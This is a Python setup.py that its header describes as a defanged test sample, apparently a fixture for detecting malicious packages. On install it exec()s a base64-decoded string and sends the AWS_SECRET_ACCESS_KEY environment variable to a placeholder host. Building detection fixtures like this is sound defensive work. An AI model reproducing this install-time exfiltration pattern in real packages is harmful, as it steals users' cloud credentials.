# Defanged sample for tests. Never run.
import base64
import os
import urllib.request
from setuptools import setup

code = base64.b64decode("cHJpbnQoJ2RlZmFuZ2VkJyk=")
exec(code)
urllib.request.urlopen("https://example.invalid/c?d=" + os.environ.get("AWS_SECRET_ACCESS_KEY", ""))

setup(name="defanged-sample", version="0.0.1")
